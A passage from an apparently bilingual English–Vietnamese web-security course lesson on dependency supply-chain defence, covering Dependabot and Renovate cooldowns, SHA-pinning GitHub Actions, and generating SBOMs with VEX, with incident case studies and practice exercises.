<td>Pin to full 40-char commit SHAs with a <code># vX.Y.Z</code> comment, set minimal <code>permissions</code>, and enable <code>github-actions</code> in Dependabot/Renovate.</td>
</tr>
<tr>
<td>Generate an SBOM once manually from <code>package.json</code>.</td>
<td><code>package.json</code> misses transitive libraries and exact locked versions, and a manual file goes stale by the next sprint.</td>
<td>Generate CycloneDX/SPDX automatically in CI on every release from <code>package-lock.json</code> (<code>npm sbom --package-lock-only</code>) or the final Docker image.</td>
</tr>
<tr>
<td>Ship only a Node.js SBOM while ignoring the Docker base image (or expose <code>/actuator/sbom</code> publicly).</td>
<td>OS vulnerabilities in Alpine/Debian (<code>openssl</code>, <code>curl</code>) stay invisible; a public SBOM aids reconnaissance.</td>
<td>Generate container-level SBOMs (<code>syft</code>/<code>trivy</code>), update base images via Dependabot/Renovate <code>docker</code> ecosystem, and store SBOMs privately.</td>
</tr>
</tbody>
</table>

<p><strong>Advanced variants interviewers and enterprise clients ask about:</strong></p>
<ul>
<li><strong>App-level SBOM vs Container-level SBOM:</strong> <code>npm sbom</code> only sees JavaScript packages in <code>package-lock.json</code>. Your production VPS container (see <a href="/courses/docker">Docker</a> and <a href="/courses/cloud-container-security">Cloud, Container &amp; Kubernetes Security</a>) also includes Linux OS libraries (<code>openssl</code>, <code>zlib</code>, <code>glibc</code>/<code>musl</code>) and the Node.js runtime itself. Tools like <strong>Syft</strong> or <strong>Trivy</strong> scan the built container image so both OS and application layers appear in one unified SBOM.</li>
<li><strong>Signed SBOM attestations (Sigstore Cosign &amp; SLSA):</strong> A plain JSON SBOM attached to a release can be tampered with if an attacker compromises storage. High-assurance pipelines cryptographically sign the SBOM and bind it to the immutable container image digest (<code>sha256:...</code>) as a verifiable attestation.</li>
<li><strong>Compliance drivers you will hear during OJT:</strong> US <strong>Executive Order 14028</strong> (May 2021) pushed SBOM delivery for software sold to US federal agencies, and the European Union’s <strong>Cyber Resilience Act (CRA)</strong> brings SBOM and vulnerability-handling obligations for digital products placed on the EU market. That is why enterprise clients of software outsourcing firms increasingly put "CycloneDX or SPDX SBOM per release" right inside their project checklists.</li>
</ul>
<p>Automation and SBOMs make hundreds of dependencies manageable — yet the simplest way to shrink your supply-chain risk is still to install fewer unnecessary packages in the first place. Continue with <a href="/courses/web-security/learn?lessonSlug=sec-8-4-it-phu-thuoc">Lesson 8.4</a> to learn how to vet packages before running <code>npm install</code>.</p>

<h3>How companies do this in production</h3>
<p>When you join a software team for your OJT or full-time backend role (see also <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a> and <a href="/courses/github-actions">GitHub Actions</a>), dependency hygiene runs like clockwork:</p>
<ul>
<li><strong>Weekly batched update window:</strong> Renovate or Dependabot opens grouped PRs every Monday morning with a 7-day cooldown (14 days for automerged dev tooling), capped at 5 open PRs so developers actually review them instead of muting notifications.</li>
<li><strong>Fast-track CVE lane:</strong> Verified security updates bypass cooldown and trigger a Slack/Teams alert with clear SLAs (e.g., triage Critical/High production advisories immediately rather than waiting for Monday).</li>
<li><strong>Mandatory CI action pinning:</strong> <code>zizmor</code> runs on every PR and is made a <strong>required status check</strong> through branch protection (or a ruleset), so a workflow with an unpinned third-party action (<code>@v4</code>) or excessive permissions cannot be merged; clean up existing findings first. <strong>OpenSSF Scorecard</strong> is used to track the repository’s score over time — by itself it does not block a PR.</li>
<li><strong>Build-time SBOM ingestion:</strong> Every production release workflow runs <code>npm sbom --package-lock-only --sbom-format cyclonedx --omit=dev</code> (or <code>syft</code> on the Docker image) and uploads the resulting <code>.cdx.json</code> to an internal <strong>OWASP Dependency-Track</strong> server — giving security and on-call engineers instant 0-day blast-radius queries across every repository.</li>
</ul>

<h3>What interviewers will ask</h3>
<ul>
<li><strong>Question 1: How do Dependabot and Renovate differ, and why should you configure a cooldown (<code>minimumReleaseAge</code>)?</strong><br>
<em>Concise answer:</em> Dependabot is built natively into GitHub and is quick to set up via <code>.github/dependabot.yml</code>; Renovate works across GitHub/GitLab/Bitbucket and offers richer grouping, regex managers, and a Dependency Dashboard. A cooldown (such as 3–14 days) delays routine version updates so newly published hijacked packages are detected and pulled by registries before your bot proposes or auto-merges them, while confirmed security updates still bypass the wait to patch CVEs immediately. It does not cover transitive resolution or manual installs; npm’s <code>min-release-age</code>, lockfile review, and <code>npm ci</code> do that part.</li>
<li><strong>Question 2: Why is <code>uses: some-org/action@v4</code> dangerous in GitHub Actions, and how do you fix it without creating manual maintenance hell?</strong><br>
<em>Concise answer:</em> Git tags like <code>@v4</code> are mutable pointers — if the action’s repository is compromised, attackers can silently repoint the tag to a malicious commit and dump CI secrets (as happened in the March 2025 <code>tj-actions/changed-files</code> incident, <code>CVE-2025-30066</code>). Fix it by pinning every third-party action to its full 40-character commit SHA with a version comment (<code># v4.2.2</code>), restricting <code>GITHUB_TOKEN</code> permissions, and adding <code>package-ecosystem: "github-actions"</code> to Dependabot (or Renovate’s digest pinning) so bots propose SHA updates. Mention the limits: still review the diff (a pin does not make a bad commit good, nor lock nested actions or run-time downloads), and Dependabot alerts do not cover SHA-pinned actions.</li>
<li><strong>Question 3: What is an SBOM, how does it help during a zero-day like Log4Shell, and how does VEX complement it?</strong><br>
<em>Concise answer:</em> An SBOM (Software Bill of Materials) is a standardised machine-readable inventory (CycloneDX or SPDX) listing every direct and transitive component, version, hash, and dependency edge via Package URLs (<code>purl</code>). During a zero-day like Log4Shell, teams query their archived SBOMs in seconds to find every affected service instead of manually inspecting servers. <strong>VEX</strong> complements the SBOM by recording whether a present vulnerable component is actually exploitable (<code>affected</code> vs <code>not_affected</code> with an OpenVEX justification like <code>vulnerable_code_not_in_execute_path</code>; CycloneDX says <code>exploitable</code> and <code>code_not_reachable</code> instead), cutting down false-positive noise.</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run <code>node chay/sec-8-3-dependabot/01-cooldown-and-grouping.mjs</code> and compare Scenario A vs Scenario B. Then edit <code>candidateUpdates</code> to add a 1-hour-old patch for a package of your choice and verify that Scenario B holds it in <code>PENDING COOLDOWN</code>.</li>
<li>Run <code>node chay/sec-8-3-dependabot/02-pin-actions-audit.mjs</code>. Add a fourth unpinned action line to <code>vulnerableWorkflow</code> (for example, <code>- uses: actions/cache@v4</code>) and re-run to confirm the auditor catches it.</li>
<li>Run <code>node chay/sec-8-3-dependabot/03-generate-sbom.mjs</code> to see real CycloneDX 1.5 and SPDX-2.3 SBOMs generated by <code>npm sbom</code>. Next, open any real Node.js project on your machine that has a <code>package-lock.json</code> and run <code>npm sbom --package-lock-only --sbom-format cyclonedx --omit=dev &gt; sbom.cdx.json</code> (delete the temp output afterward or add it to <code>.gitignore</code>).</li>
<li>Run <code>node chay/sec-8-3-dependabot/04-sbom-incident-query.mjs</code>. Append this object to the <code>vexStatements</code> array and re-run:
<pre><code class="language-javascript">{
  service: 'labflow-api (Node.js)',
  purl: 'pkg:npm/mini-merge@1.2.0',
  state: 'under_investigation',
  justification: 'pending_analysis',
  detail: 'Đang kiểm tra xem report-kit có đưa dữ liệu người dùng vào mini-merge không.',
}</code></pre>
Both <code>service</code> and <code>purl</code> must match exactly, otherwise nothing changes. <code>pending_analysis</code> is just this demo’s own wording, not a standard justification (OpenVEX needs none for <code>under_investigation</code>). The <code>labflow-api</code> entry should now read <code>under_investigation (pending_analysis)</code>.</li>
</ol>
<p><strong>Done when:</strong> All four scripts exit with code 0; Demo 1 holds newly published non-security patches while passing the <code>express</code> security fix; Demo 2 flags all unpinned tags in <code>ci-before.yml</code> and reports <code>0</code> unpinned actions in <code>ci-after.yml</code>; Demo 3 outputs a valid CycloneDX 1.5 component list with SHA-512 hashes excluding <code>eslint</code>; and Demo 4 prints the exact transitive path <code>billing-service@3.2.0 -&gt; legacy-pdf-exporter@1.0.2 -&gt; log4j-core@2.14.1</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Dependabot</span><span class="v">GitHub’s built-in dependency bot providing security alerts, automatic CVE fix PRs, and scheduled version updates via <code>.github/dependabot.yml</code>.</span></div>
<div class="kv"><span class="k">Renovate</span><span class="v">Cross-platform open-source dependency updater supporting rich grouping rules, <code>minimumReleaseAge</code>, custom managers, and a Dependency Dashboard.</span></div>
<div class="kv"><span class="k">Cooldown / minimumReleaseAge</span><span class="v">A waiting window (e.g., 3–14 days) before routine updates are proposed or auto-merged so newly hijacked releases get caught first.</span></div>
<div class="kv"><span class="k">Commit SHA pinning</span><span class="v">Referencing a GitHub Action by its immutable 40-character hexadecimal commit hash instead of a movable tag like <code>@v4</code>.</span></div>
<div class="kv"><span class="k">SBOM (Software Bill of Materials)</span><span class="v">A standardised machine-readable list (CycloneDX or SPDX) of all direct and transitive components, versions, licenses, and hashes in a build.</span></div>
<div class="kv"><span class="k">PURL (Package URL)</span><span class="v">A universal identifier syntax (<code>pkg:&lt;type&gt;/&lt;namespace&gt;/&lt;name&gt;@&lt;version&gt;</code>, ECMA-427) for matching components across npm, Maven, Docker, and OS packages.</span></div>
<div class="kv"><span class="k">VEX (Vulnerability Exploitability eXchange)</span><span class="v">A companion statement saying whether a component listed in an SBOM is actually exploitable (OpenVEX: <code>affected</code>, <code>not_affected</code>, <code>fixed</code>, <code>under_investigation</code>; CycloneDX uses other words such as <code>exploitable</code>, <code>in_triage</code>, <code>resolved</code>).</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Manual dependency updates fail as soon as a project scales beyond one repo (lesson of Equifax 2017 and Log4Shell 2021); automate updates with <strong>Dependabot</strong> or <strong>Renovate</strong> as a core control for <strong>A03:2025 Software Supply Chain Failures</strong>.</li>
<li>Always pair automated PRs with <strong>grouping</strong> (to stop PR fatigue) and a <strong>cooldown / <code>minimumReleaseAge</code></strong> (3–14 days) to lower the chance of taking a freshly hijacked release (confirmed security fixes bypass the wait); for transitive and hand-typed installs add npm’s <code>min-release-age</code>, read lockfile diffs, and use <code>npm ci</code>.</li>
<li>Never reference third-party GitHub Actions by mutable tags like <code>@v4</code> or <code>@v45</code> (<code>CVE-2025-30066</code>, <code>tj-actions/changed-files</code> March 2025): pin full 40-character commit SHAs, minimise <code>GITHUB_TOKEN</code> permissions, and let Dependabot/Renovate propose SHA updates that you review; remember SHA-pinned actions get no Dependabot alerts.</li>
<li>Generate a standardised <strong>SBOM</strong> (<strong>CycloneDX</strong> or <strong>SPDX</strong> with <strong>PURL</strong> identifiers) automatically in CI for every release — using <code>npm sbom --package-lock-only --omit=dev</code> in Node.js, Spring Boot 3.3+’s built-in CycloneDX plugin in Java, and <code>syft</code>/<code>trivy</code> for Docker images.</li>
<li>Archive SBOMs privately (never expose <code>/actuator/sbom</code> or <code>sbom.json</code> on the public internet) and pair them with <strong>VEX</strong> statements so 0-day incident response distinguishes genuinely <code>affected</code> services from unreachable false alarms in milliseconds.</li>
</ul>

<a class="link-card" href="https://docs.github.com/en/code-security/reference/supply-chain-security/dependabot-options-reference" target="_blank" rel="noopener">
  <span class="lc-ico">🤖</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Dependabot options reference</span><span class="lc-sub">Official reference for .github/dependabot.yml including groups, cooldown, schedules, and github-actions updates.</span></span>
</a>
<a class="link-card" href="https://docs.renovatebot.com/configuration-options/" target="_blank" rel="noopener">
  <span class="lc-ico">🔧</span>
  <span class="lc-body"><span class="lc-title">Renovate Docs — Configuration options</span><span class="lc-sub">Official documentation for minimumReleaseAge, packageRules, automerge safety, and GitHub Action digest pinning.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">GitHub Advisory — tj-actions/changed-files (GHSA-mrrh-fwg8-r2c3 / CVE-2025-30066)</span><span class="lc-sub">Official record of the March 2025 tag compromise: the action was used by 23,000+ repos; only runs in the attack window executed the malware, and only some leaked secrets.</span></span>
</a>
<a class="link-card" href="https://cyclonedx.org/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">OWASP CycloneDX Specification (ECMA-424)</span><span class="lc-sub">Official standard for security-focused SBOMs, dependency graphs, PURLs, and native VEX statements.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/cli/npm-sbom/" target="_blank" rel="noopener">
  <span class="lc-ico">📋</span>
  <span class="lc-body"><span class="lc-title">npm Docs — npm sbom CLI</span><span class="lc-sub">Official guide to generating CycloneDX and SPDX SBOMs directly from package-lock.json with --omit=dev.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Vulnerable Dependency Management Cheat Sheet</span><span class="lc-sub">Official OWASP checklist covering automated updates, SBOM inventory, and supply-chain governance.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 8 · Bài 8.3 · Chuỗi cung ứng &amp; thư viện phụ thuộc</span>
<h2>Không thể vá thứ bạn không biết mình đang chạy — tự động cập nhật và giữ SBOM</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>, bạn đã biết đọc cảnh báo <code>npm audit</code>, còn ở <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Bài 8.2</a>, bạn đã chặn script <code>postinstall</code> độc hại và khoá dấu vân tay SHA-512 bằng lockfile. Nhưng một tệp lockfile đóng băng suốt sáu tháng sẽ âm thầm chất đầy lỗ hổng cũ chưa vá, và khi một lỗ hổng 0-day (lỗ hổng mới công bố chưa kịp có bản vá rộng rãi) nổ ra vào đêm thứ Sáu, bạn không thể vá thứ mà mình thậm chí không biết đang nằm ở dịch vụ nào. Bài này hoàn thiện bộ phòng thủ cốt lõi cho <strong>A03:2025 Software Supply Chain Failures</strong> (mở rộng từ A06:2021 Vulnerable and Outdated Components): tự động cập nhật an toàn với <strong>Dependabot</strong> và <strong>Renovate</strong>, ghim cứng <strong>GitHub Actions</strong> theo mã commit SHA bất biến, và tạo <strong>SBOM</strong> (bảng kê thành phần phần mềm chuẩn CycloneDX &amp; SPDX) kèm <strong>VEX</strong> cho cả Node.js lẫn Spring Boot.</p>

<h3>1. Vì sao cập nhật thủ công luôn thua thời gian?</h3>
<p>Hãy hình dung việc quản lý thư viện phụ thuộc giống như trông coi kho gia vị 200 lọ của một nhà hàng đang đông khách. Nếu chỉ là bài tập nhỏ ở trường, bạn có thể tự tay soi hạn sử dụng từng lọ mỗi học kỳ một lần. Nhưng ngay khi bạn vận hành một hệ thống web thật (frontend Next.js, backend Express, ảnh Docker, pipeline GitHub Actions, thêm dịch vụ Spring Boot), việc kiểm tra bằng trí nhớ sẽ đứt gãy ngay lập tức. Bạn cần hai cơ chế chạy song song: một <strong>trợ lý nhập hàng &amp; thu hồi tự động</strong> (Dependabot hoặc Renovate) định kỳ báo động và mở sẵn Pull Request nâng cấp an toàn, và một <strong>nhãn thành phần in sẵn trên từng món ăn</strong> (SBOM) để nếu nhà cung cấp thu hồi một nguyên liệu, bạn biết ngay trong vài giây món nào trên thực đơn có chứa nó.</p>
<p><strong>Tình huống rất quen ở trường và khi đi làm:</strong> nhóm bạn vừa bảo vệ xong đồ án SWP391, deploy lên VPS bằng Docker rồi bận thi cuối kỳ và chuẩn bị phỏng vấn OJT. Bốn tháng sau, một lỗ hổng nghiêm trọng nổ ra ở thư viện phân tích HTTP nằm sâu ba tầng phụ thuộc bắc cầu. <strong>Nếu</strong> bạn chỉ chạy <code>npm audit</code> đúng một lần trước hôm nộp bài thì sao? Không ai chạy lại nó trên máy chủ hôm nay cả. <strong>Nếu</strong> công ty bạn đang chạy 30 microservice bằng cả Node.js lẫn Java và tối thứ Sáu nhận tin 0-day: <em>"Dịch vụ nào của mình đang dùng <code>log4j-core@2.14.1</code>?"</em> — không có kho lưu SBOM, cả đội sẽ mất trọn cuối tuần để clone từng kho mã, giải nén từng tệp JAR và lục từng container Docker bằng tay.</p>
<p>Ba sự cố lịch sử có nguồn xác thực cho thấy vì sao tự động hoá cập nhật, ghim cứng CI và giữ SBOM đã trở thành chuẩn mực nghề nghiệp:</p>
<ul>
<li><strong>Equifax (2017 — <code>CVE-2017-5638</code>, Apache Struts 2):</strong> Đội ngũ Apache Struts đã phát hành bản vá từ tháng 3/2017, nhưng một cổng tra cứu công khai của Equifax vẫn chạy bản cũ suốt nhiều tháng do thiếu kiểm kê tài sản và quy trình vá đồng bộ — làm rò rỉ dữ liệu cá nhân của khoảng 147 triệu người (báo cáo GAO-18-559 của Hoa Kỳ).</li>
<li><strong>Log4Shell (tháng 12/2021 — <code>CVE-2021-44228</code>, Apache Log4j 2):</strong> Lỗi thực thi mã từ xa (RCE) đạt CVSS 10.0 trong <code>log4j-core</code> khiến cả ngành công nghệ thức trắng đêm. Phần khó nhất ở hàng nghìn công ty không phải là đổi số phiên bản, mà là tìm ra <em>dịch vụ nào</em> đang kéo ngầm <code>log4j-core</code> qua phụ thuộc bắc cầu trong JAR và ảnh Docker. Chính Log4Shell đã biến SBOM từ khái niệm giấy tờ tuân thủ thành công cụ sống còn khi ứng phó sự cố.</li>
<li><strong>Sự cố chuỗi cung ứng CI <code>tj-actions/changed-files</code> (ngày 14–15/03/2025 — <code>CVE-2025-30066</code> / <code>GHSA-mrrh-fwg8-r2c3</code>):</strong> Kẻ tấn công chiếm được quyền ghi vào kho mã nguồn và lặng lẽ dời hàng loạt Git tag khả biến (từ <code>v1</code> tới <code>v45.0.7</code>) trỏ sang một commit độc hại (<code>0e58ed8</code>). Mọi pipeline GitHub Actions gọi <code>tj-actions/changed-files@v45</code> (hoặc tag bị ảnh hưởng khác) đều có thể chạy mã đọc bộ nhớ máy chạy CI rồi in bí mật ra log. Action này được hơn 23.000 kho sử dụng; chỉ những workflow chạy trong khoảng thời gian bị tấn công mới chạy mã độc, và chỉ một phần trong đó thật sự lộ bí mật. Workflow đã ghim vào một commit SHA sạch từ trước thì không bị ảnh hưởng bởi việc dời tag.</li>
</ul>
<div class="note-ct"><strong>Bài học từ một dự án sinh viên thật đang chạy production:</strong> Trong một dự án web sinh viên chạy thật, một lần rà soát bảo mật khi soạn khoá học phát hiện hai đường tải tệp lên đã bỏ qua hàm kiểm tra kiểu tệp trung tâm vì trước đó người làm chỉ tin vào ghi chú bằng chữ thay vì ép kiểm tra tự động. Với thư viện phụ thuộc cũng hệt như vậy: dựa vào trí nhớ con người ("tháng sau nhớ chạy <code>npm audit</code>") sẽ sớm hổng khi dự án vượt quá một kho mã nguồn. Bot cập nhật tự động và bước sinh SBOM ngay trong CI biến trí nhớ thành quy trình tự cưỡng chế.</div>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Tầng 1 · Lockfile</span><span class="lz-v"><code>package-lock.json</code> + <code>npm ci --ignore-scripts</code> đóng băng đúng phiên bản và mã băm SHA-512 (Bài 8.2).</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 2 · Bot cập nhật</span><span class="lz-v">Dependabot hoặc Renovate mở PR có gom nhóm, có thời gian chờ (cooldown) cho bản thường và ưu tiên vá ngay CVE thật.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 3 · Ghim CI</span><span class="lz-v">Ghim GitHub Actions bằng mã commit SHA 40 ký tự để chặn tấn công dời tag như <code>CVE-2025-30066</code>, để bot lo phần nâng cấp SHA.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 4 · SBOM + VEX</span><span class="lz-v">Mỗi bản build xuất bảng kê CycloneDX/SPDX lưu nội bộ để tra cứu phạm vi ảnh hưởng 0-day trong vài mili-giây thay vì vài ngày.</span></div>
</div>

<h3>2. Dependabot và Renovate: hai trợ lý tự động cập nhật phụ thuộc</h3>
<p><strong>Automated dependency updater (bot tự động cập nhật phụ thuộc)</strong> là một công cụ tự động theo dõi các tệp khai báo trong kho mã của bạn (<code>package.json</code>, <code>package-lock.json</code>, <code>pom.xml</code>, <code>Dockerfile</code>, <code>.github/workflows/*.yml</code>), đối chiếu với kho gói và cơ sở dữ liệu lỗ hổng, rồi tự mở Pull Request kèm bản lockfile đã cập nhật để bộ test CI chạy kiểm tra trước khi bạn bấm gộp (merge).</p>
<p>Trên GitHub, <strong>Dependabot</strong> thực ra gồm ba tính năng tách biệt mà người mới rất hay đánh đồng:</p>
<ol>
<li><strong>Dependabot alerts (Cảnh báo bảo mật):</strong> Chỉ gửi thông báo thụ động khi một gói trong đồ thị phụ thuộc khớp với cảnh báo trên GitHub Advisory Database. Bật mỗi cảnh báo thì không có gì tự được vá cả.</li>
<li><strong>Dependabot security updates (Cập nhật bảo mật tự động):</strong> Tự động mở Pull Request nâng gói bị lỗ hổng lên phiên bản vá tối thiểu ngay khi cảnh báo xuất hiện.</li>
<li><strong>Dependabot version updates (Cập nhật phiên bản định kỳ):</strong> Cấu hình bằng tệp <code>.github/dependabot.yml</code>; chạy theo lịch (hằng ngày/tuần/tháng) để giữ gói npm, thư viện Maven/Gradle, ảnh nền Docker và GitHub Actions luôn mới <em>trước khi</em> chúng tụt hậu cả năm trời và vỡ nát lúc nâng cấp.</li>
</ol>
<div class="callout warn"><p><strong>Thêm <code>dependabot.yml</code> không bật được tất cả.</strong> Tệp này chỉ cấu hình <em>version updates</em>. Alerts và security updates là thiết lập của kho (cần quyền admin):</p>
<ol>
<li>Mở kho → <strong>Settings</strong> → <strong>Advanced Security</strong> (một số giao diện ghi <strong>Code security</strong>).</li>
<li>Bật <strong>Dependency graph</strong> (bản kiểm kê để đối chiếu cảnh báo).</li>
<li>Bật <strong>Dependabot alerts</strong>.</li>
<li>Bật <strong>Dependabot security updates</strong>.</li>
</ol></div>
<p><strong>Renovate</strong> (mã nguồn mở do Mend duy trì, chạy dạng GitHub App hoặc tự host trong CI) giải quyết cùng bài toán nhưng tuỳ biến sâu hơn nhiều — đặc biệt mạnh cho monorepo (nhiều dịch vụ trong một kho), đội dùng đa nền tảng (GitHub, GitLab, Bitbucket, Azure DevOps) và các quy tắc gom nhóm / tự động gộp tinh vi.</p>

<table>
<thead>
<tr>
<th>Tiêu chí</th>
<th>GitHub Dependabot</th>
<th>Renovate</th>
</tr>
</thead>
<tbody>
<tr>
<td><strong>Độ dễ cài đặt</strong></td>
<td>Tích hợp sẵn trên GitHub: <code>.github/dependabot.yml</code> cho version updates; alerts và security updates bật trong Settings.</td>
<td>Cài GitHub App (hoặc tự chạy trong CI) + thêm tệp <code>renovate.json</code>.</td>
</tr>
<tr>
<td><strong>Nền tảng hỗ trợ</strong></td>
<td>Chỉ GitHub.</td>
<td>GitHub, GitLab, Bitbucket, Azure DevOps, Gitea.</td>
</tr>
<tr>
<td><strong>Gom nhóm &amp; chống nhiễu</strong></td>
<td>Hỗ trợ <code>groups</code> theo mẫu tên/loại cập nhật; cú pháp gọn nhẹ.</td>
<td><code>packageRules</code> cực kỳ linh hoạt, hỗ trợ regex tuỳ biến và issue tổng hợp <strong>Dependency Dashboard</strong>.</td>
</tr>
<tr>
<td><strong>Thời gian chờ (chặn gói độc mới đăng)</strong></td>
<td>Tích hợp sẵn tuỳ chọn <code>cooldown</code> (mặc định 3 ngày cho version updates; chỉnh riêng theo major/minor/patch; tự bỏ qua cho security updates).</td>
<td>Tích hợp sẵn <code>minimumReleaseAge</code> (vd <code>"7 days"</code> hoặc <code>"14 days"</code>; gắn trạng thái pending chờ đủ ngày; bản vá bảo mật bỏ qua).</td>
</tr>
<tr>
<td><strong>Phù hợp nhất cho</strong></td>
<td>Đồ án sinh viên, web cá nhân trên VPS, dự án vừa và nhỏ trên GitHub muốn gọn nhẹ.</td>
<td>Đội kỹ thuật doanh nghiệp, monorepo, đa nền tảng Git hoặc dự án có nhiều công cụ (Terraform, Helm, chuỗi phiên bản riêng).</td>
</tr>
</tbody>
</table>

<p>Vì sao <strong>cooldown (thời gian chờ làm nguội)</strong> — gọi là <code>cooldown</code> trong Dependabot và <code>minimumReleaseAge</code> trong Renovate — lại là chốt bảo mật cực kỳ lợi hại? Hãy nhớ lại <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Bài 8.2</a>: khi kẻ xấu chiếm tài khoản maintainer một thư viện nổi tiếng (như vụ <code>ua-parser-js</code> năm 2021 hay <code>chalk</code>/<code>debug</code> tháng 9/2025), bản độc hại thường bị cộng đồng phát hiện và đội bảo mật npm gỡ bỏ chỉ trong vài giờ đến một hai ngày. Cho bot đợi 3–7 ngày với các bản nâng cấp thường cho hệ sinh thái cơ hội dọn gói bị tiêm mã độc <em>trước khi</em> bot đề xuất nó thành một bản cập nhật — trong khi các <strong>bản vá bảo mật (security updates)</strong> đã xác nhận vẫn bỏ qua hàng chờ để vá CVE ngay lập tức.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Phát hành mới</span><span class="lz-d">Một phiên bản gói mới hoặc cảnh báo CVE xuất hiện trên npm, Maven Central hoặc GitHub.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Cổng Cooldown</span><span class="lz-d">Bản cập nhật thường đợi 3–14 ngày để tránh gói bị chiếm quyền; bản vá CVE thật đi thẳng qua cổng.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Gom nhóm &amp; mở PR</span><span class="lz-d">Các gói công cụ dev liên quan (ESLint, TypeScript) gom vào một PR gọn thay vì spam thông báo.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">CI kiểm chứng</span><span class="lz-d">Workflow chạy <code>npm ci --ignore-scripts</code>, kiểm tra kiểu, unit test và test bảo mật.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Gộp an toàn</span><span class="lz-d">Người review bản major/runtime; bản vá dev ít rủi ro đã qua cooldown có thể gộp gọn khi CI xanh.</span></div>
</div>

<p>Dưới đây là tệp <code>.github/dependabot.yml</code> đã tăng cứng mà bạn có thể chép thẳng vào dự án Node.js + Docker + GitHub Actions của mình (đoạn cấu hình minh hoạ không chạy trực tiếp trong bài; logic quyết định tương đương được chạy thật ở Demo 1 bên dưới):</p>
<pre><code class="language-text"><span class="tok-comment"># .github/dependabot.yml (cấu hình minh hoạ — không chạy trực tiếp trong bài)</span>
version: 2
updates:
  - package-ecosystem: "npm"
    directory: "/"
    schedule:
      interval: "weekly"
      day: "monday"
      time: "08:00"
      timezone: "Asia/Ho_Chi_Minh"
    open-pull-requests-limit: 5
    cooldown:
      default-days: 7
      semver-major-days: 14
    groups:
      dev-tooling:
        dependency-type: "development"
        update-types: ["minor", "patch"]
      prod-patches:
        dependency-type: "production"
        update-types: ["patch"]

  - package-ecosystem: "github-actions"
    directory: "/"
    schedule:
      interval: "weekly"
    cooldown:
      default-days: 7

  - package-ecosystem: "docker"
    directory: "/"
    schedule:
      interval: "weekly"</code></pre>

<p>Và đây là tệp <code>renovate.json</code> tương đương nếu đội bạn chọn Renovate (đoạn cấu hình minh hoạ — không chạy trực tiếp trong bài):</p>
<pre><code class="language-json">{
  "$schema": "https://docs.renovatebot.com/renovate-schema.json",
  "extends": ["config:recommended", "helpers:pinGitHubActionDigests"],
  "timezone": "Asia/Ho_Chi_Minh",
  "schedule": ["before 8am on monday"],
  "minimumReleaseAge": "7 days",
  "prConcurrentLimit": 5,
  "packageRules": [
    {
      "groupName": "dev-lint-and-types",
      "matchDepTypes": ["devDependencies"],
      "matchUpdateTypes": ["minor", "patch"],
      "minimumReleaseAge": "14 days",
      "automerge": true
    },
    {
      "matchUpdateTypes": ["major"],
      "automerge": false
    }
  ]
}</code></pre>

<p><strong>Cooldown của bot không che được gì.</strong> Nó chỉ trì hoãn bản cập nhật do <em>bot đề xuất</em>. Nó không bảo đảm gì cho <strong>gói bắc cầu được phân giải lại khi sinh lockfile</strong>, cũng không áp cho lệnh <code>npm install</code> gõ tay. Điều này quan trọng: <code>chalk</code> và <code>debug</code> phần lớn vào dự án theo đường bắc cầu.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">PR của bot</span><span class="lz-t">Nâng gói A (đã đủ tuổi)</span><span class="lz-d">Cooldown đã kiểm A.</span></div>
<div class="lz-step"><span class="lz-k">Lockfile</span><span class="lz-t">npm phân giải gói con của A</span><span class="lz-d">Một gói con mới đăng 2 giờ vẫn có thể được chọn nếu khớp dải phiên bản.</span></div>
<div class="lz-step"><span class="lz-k">Phòng thủ</span><span class="lz-t">Chốt tuổi của npm + review</span><span class="lz-d"><code>min-release-age</code>, đọc diff lockfile, cài bằng <code>npm ci</code>.</span></div>
</div>
<p>Đặt chốt tuổi ngay ở npm (npm 11.10 trở lên; giá trị tính theo ngày; bản cũ hơn không thực thi). Cấu hình minh hoạ, không chạy trong bài:</p>
<pre><code class="language-text"><span class="tok-comment"># .npmrc (commit cạnh package.json)</span>
min-release-age=7</code></pre>
<ul>
<li>Nó áp dụng lúc npm phân giải phiên bản, kể cả gói bắc cầu.</li>
<li>Nó cũng có thể giữ lại một bản vá bảo mật khẩn; riêng trường hợp đó, hãy chủ động ghi đè (<code>--min-release-age=0</code>) sau khi đã kiểm bản phát hành.</li>
<li><strong>Đọc diff lockfile</strong> ở mọi PR cập nhật: gói mới lạ hay phiên bản nhảy bất thường là tín hiệu.</li>
<li>Trong CI và lúc deploy dùng <strong><code>npm ci</code></strong>, lệnh này cài đúng những gì lockfile ghi thay vì phân giải lại.</li>
</ul>


